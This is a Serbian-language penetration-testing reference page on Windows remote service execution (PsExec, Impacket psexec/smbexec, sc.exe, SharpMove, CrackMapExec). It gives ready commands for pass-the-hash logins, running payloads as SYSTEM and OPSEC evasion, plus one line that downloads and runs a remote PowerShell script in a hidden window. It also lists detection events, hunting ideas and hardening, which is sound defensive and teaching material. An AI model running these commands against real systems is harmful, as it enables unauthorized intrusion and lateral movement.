# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>Udaljeno izvršavanje usluga (PsExec, WinExec, ScExec, SMBExec, SCMExec)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>Kako funkcionišu

Ove tehnike zloupotrebljavaju Windows Service Control Manager (SCM) putem SMB/RPC protokola za udaljeno izvršavanje komandi na ciljnom računaru. Service Control Manager Remote Protocol (SCMR) je interfejs zasnovan na RPC-u za konfigurisanje i upravljanje Windows uslugama na udaljenom računaru. Uz odgovarajuće dozvole, operater može da kreira ili ponovo konfiguriše uslugu čija putanja do binarne datoteke sadrži komandu, a zatim da pokrene tu uslugu i tako je izvrši na daljinu.<sup>[[5]](#references)</sup> Uobičajeni tok je:

1. Autentifikujte se na ciljnom računaru putem SMB/RPC protokola (TCP/445); pristupite deljenoj fascikli ADMIN$ ako izabrana varijanta zahteva da se tamo smesti datoteka ili preuzme izlaz.
2. Kopirajte izvršnu datoteku ili navedite komandnu liniju LOLBAS-a koju će usluga pokrenuti.
3. Udaljeno kreirajte uslugu putem SCM-a (MS-SCMR preko \PIPE\svcctl) i usmerite je na tu komandu ili binarnu datoteku.
4. Pokrenite uslugu da biste izvršili korisni sadržaj, a po želji i uhvatili stdin/stdout putem imenovane cevi.
5. Zaustavite uslugu i očistite za sobom (obrišite uslugu i sve ostavljene binarne datoteke).

Requirements/prereqs:
- Lokalni administrator na ciljnom računaru (SeCreateServicePrivilege) ili izričita prava za kreiranje usluga na ciljnom računaru.
- SMB (445) mora biti dostupan, a upravljanje udaljenim uslugama dozvoljeno kroz zaštitni zid računara; ADMIN$ mora biti dostupan za varijante koje ga koriste za smeštanje datoteke ili preuzimanje izlaza.
- Udaljena ograničenja UAC-a: kod lokalnih naloga filtriranje tokena može da blokira administratorski pristup preko mreže, osim ako se koristi ugrađeni nalog Administrator ili LocalAccountTokenFilterPolicy=1.
- Kerberos naspram NTLM-a: korišćenje imena računara/FQDN-a omogućava Kerberos; povezivanje preko IP adrese često se prebacuje na NTLM (što može biti blokirano u pooštreno zaštićenim okruženjima).

Ako nije naveden nalog usluge, `CreateService` koristi `LocalSystem`, koji ima široka lokalna ovlašćenja. Ovo objašnjava ozbiljan uticaj uspešnog izvršavanja putem SCM-a. Ono samo po sebi ne isključuje UAC niti Microsoft Defender: pozivaocu su i dalje potrebna prava za udaljeni SCM, a bezbednosne kontrole krajnjih tačaka mogu da pregledaju ili blokiraju uslugu ili korisni sadržaj.<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>Ručno korišćenje ScExec/WinExec putem sc.exe

U nastavku je prikazan osnovni pristup kreiranju usluge. Izvršna datoteka usluge može biti prebačena EXE datoteka ili LOLBAS alat kao što su cmd.exe ili powershell.exe.

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- Očekujte grešku zbog isteka vremena prilikom pokretanja EXE datoteke koja nije usluga; izvršavanje će se ipak dogoditi.
- Da biste bili manje upadljivi sa stanovišta OPSEC-a, dajte prednost komandama bez datoteka (cmd /c, powershell -enc) ili obrišite prebačene artefakte.

Detaljnija uputstva potražite na: https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>Alati i primeri

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>Sysinternals alat PsExec.exe

- Klasični administratorski alat koji koristi SMB za isporuku datoteke PSEXESVC.exe u ADMIN$, instalira privremenu uslugu (podrazumevani naziv PSEXESVC) i prosleđuje ulazno-izlazne podatke preko imenovanih cevi.
- Primeri upotrebe:<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- Možete ga pokrenuti direktno sa Sysinternals Live preko WebDAV-a:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

OPSEC
- Ostavlja događaje instalacije/deinstalacije usluge (naziv usluge je često PSEXESVC, osim ako se koristi -r) i kreira C:\Windows\PSEXESVC.exe tokom izvršavanja.

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py (nalik na PsExec)

- Koristi ugrađenu uslugu nalik na RemCom. Preko ADMIN$ isporučuje prolaznu binarnu datoteku usluge (obično pod nasumično generisanim nazivom), kreira uslugu (podrazumevano često RemComSvc) i prosleđuje ulazno-izlazne podatke preko imenovane cevi.

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

Na Kali sistemu, primeri za Impacket mogu se nalaziti u direktorijumu `/usr/share/doc/python3-impacket/examples/`. Ako lozinka nije navedena, alat će zatražiti da je unesete. Impacketov `-k` zahteva Kerberos autentifikaciju umesto NTLM-a, obično koristeći trenutnu keširanu akreditaciju ili navedene akreditacije.

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

Tragovi
- Privremena EXE datoteka u C:\Windows\ (8 nasumičnih znakova). Podrazumevani naziv usluge je RemComSvc, osim ako se ne promeni.

### Impacket smbexec.py (SMBExec)

- Kreira privremenu uslugu koja pokreće cmd.exe i koristi imenovanu cev za ulazno-izlazne podatke. Uglavnom izbegava isporuku celokupnog EXE sadržaja; izvršavanje komandi je poluinteraktivno.

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral i SharpMove

- [SharpLateral](https://github.com/mertdas/SharpLateral) (C#) implementira nekoliko metoda bočnog kretanja, uključujući izvršavanje preko usluge.

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- [SharpMove](https://github.com/0xthirteen/SharpMove) podržava autentifikovano udaljeno izvršavanje preko SCM-a i nekoliko drugih Windows mehanizama, uključujući izmenu/kreiranje usluga.

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- Možete koristiti i CrackMapExec za izvršavanje preko različitih pozadinskih mehanizama (psexec/smbexec/wmiexec):

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>SCMExec pomoću SharpMove-a

SCM radnja kreira uslugu pod nazivom `WindowsDebug` i usmerava je na sadržaj koji je već prisutan na udaljenom računaru.<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC, otkrivanje i tragovi

Uobičajeni tragovi na računaru/mreži pri korišćenju tehnika nalik na PsExec:
- Bezbednosni događaji 4624 (tip prijave 3) i 4672 (posebne privilegije) na ciljnom računaru za korišćeni administratorski nalog.
- Bezbednosni događaji 5140/5145 za deljene datoteke i detalje o deljenim datotekama, koji prikazuju pristup ADMIN$-u i kreiranje/upisivanje binarnih datoteka usluge (npr. PSEXESVC.exe ili .exe datoteke sa nasumičnim nazivom od 8 znakova).
- **Sistem** 7045 iz Service Control Manager-a za instalaciju usluge na ciljnom računaru: nazivi kao što su PSEXESVC, RemComSvc ili prilagođeni (`-r` / `-service-name`). Ovo potvrđuje da je usluga instalirana, ali ne i da je njena izvršna datoteka pokrenuta. Povežite vremensku oznaku i putanju do slike sa događajima procesa ili odgovarajućim zapisom o preuzimanju slike servisa, ako je dostupan.<sup>[[4]](#references)</sup>
- Sysmon 1 (kreiranje procesa) za services.exe ili sliku servisa, 3 (mrežna veza), 11 (kreiranje datoteke) u C:\Windows\, 17/18 (kreiran/povezan kanal) za kanale kao što su \\.\pipe\psexesvc, \\.\pipe\remcom_*, ili njihove nasumično generisane varijante.
- Artefakt registra za EULA uslove kompanije Sysinternals: HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1 na računaru operatera (ako nije potisnut).

Ideje za potragu
- Upozoravajte na instalacije servisa čiji ImagePath sadrži cmd.exe /c, powershell.exe ili lokacije TEMP.
- Potražite kreiranje procesa kod kojih je ParentImage C:\Windows\PSEXESVC.exe ili procese-potomke procesa services.exe koji se izvršavaju kao LOCAL SYSTEM i pokreću komandne interpretere.
- Označite imenovane kanale čiji se nazivi završavaju sa -stdin/-stdout/-stderr ili poznate nazive kanala PsExec klonova.

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>Otklanjanje uobičajenih problema
- Pristup je odbijen (5) pri kreiranju servisa: korisnik zapravo nema lokalna administratorska prava, UAC ograničava udaljene veze lokalnih naloga ili EDR zaštita od neovlašćenih izmena štiti putanju binarne datoteke servisa.
- `The network path was not found (53)` ili nije moguće povezivanje sa ADMIN$: zaštitni zid blokira SMB/RPC ili su administratorski deljeni resursi onemogućeni.
- Kerberos ne radi, a NTLM je blokiran: povežite se pomoću imena računara/FQDN-a (ne IP adrese), proverite da li su SPN-ovi ispravni ili, pri korišćenju Impacket-a, navedite -k/-no-pass uz tikete.
- Pokretanje servisa ističe, ali je korisni teret pokrenut: očekivano ako datoteka nije pravi binarni fajl servisa; sačuvajte izlaz u datoteku ili koristite smbexec za ulaz/izlaz uživo.

## <span class="translation-source-anchor" id="hardening-notes"></span>Напомене о ојачавању безбедности
- Windows 11 24H2 i Windows Server 2025 podrazumevano zahtevaju SMB potpisivanje za odlazne veze (i dolazne veze u Windowsu 11). To ne ometa legitimno korišćenje PsExec-a sa važećim akreditivima, ali sprečava zloupotrebu SMB posredničkog prenosa bez potpisa i može uticati na uređaje koji ne podržavaju potpisivanje.<sup>[[2]](#references)</sup>
- Novo blokiranje NTLM-a u SMB klijentu (Windows 11 24H2/Server 2025) može da spreči vraćanje na NTLM pri povezivanju preko IP adrese ili sa serverima koji ne koriste Kerberos. U ojačanim okruženjima to će onemogućiti PsExec/SMBExec zasnovane na NTLM-u; koristite Kerberos (ime računara/FQDN) ili podesite izuzetke ako je to opravdano.<sup>[[2]](#references)</sup>
- Načelo najmanjih privilegija: smanjite broj članova grupe lokalnih administratora, dajte prednost administriranju po principima Just-in-Time/Just-Enough Admin, nametnite korišćenje LAPS-a i nadgledajte instalacije servisa 7045 i šaljite upozorenja o njima.

## <span class="translation-source-anchor" id="see-also"></span>Pogledajte i

- Udaljeno izvršavanje zasnovano na WMI-ju (često bez datoteka):

{{#ref}}
./wmiexec.md
{{#endref}}

- Udaljeno izvršavanje zasnovano na WinRM-u:

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [PsExec - Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [Ojačavanje SMB bezbednosti u Windows Serveru 2025 i Windowsu 11](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [Korišćenje akreditiva za preuzimanje kontrole nad Windows računarima — 2. deo (PSExec i servisi)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft – Rešavanje problema sa neočekivanim ponovnim pokretanjem pomoću sistemskih evidencija događaja](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Microsoft Open Specifications – pregled protokola Service Control Manager Remote](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub - SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn - налог LocalSystem](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn - функција `CreateService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
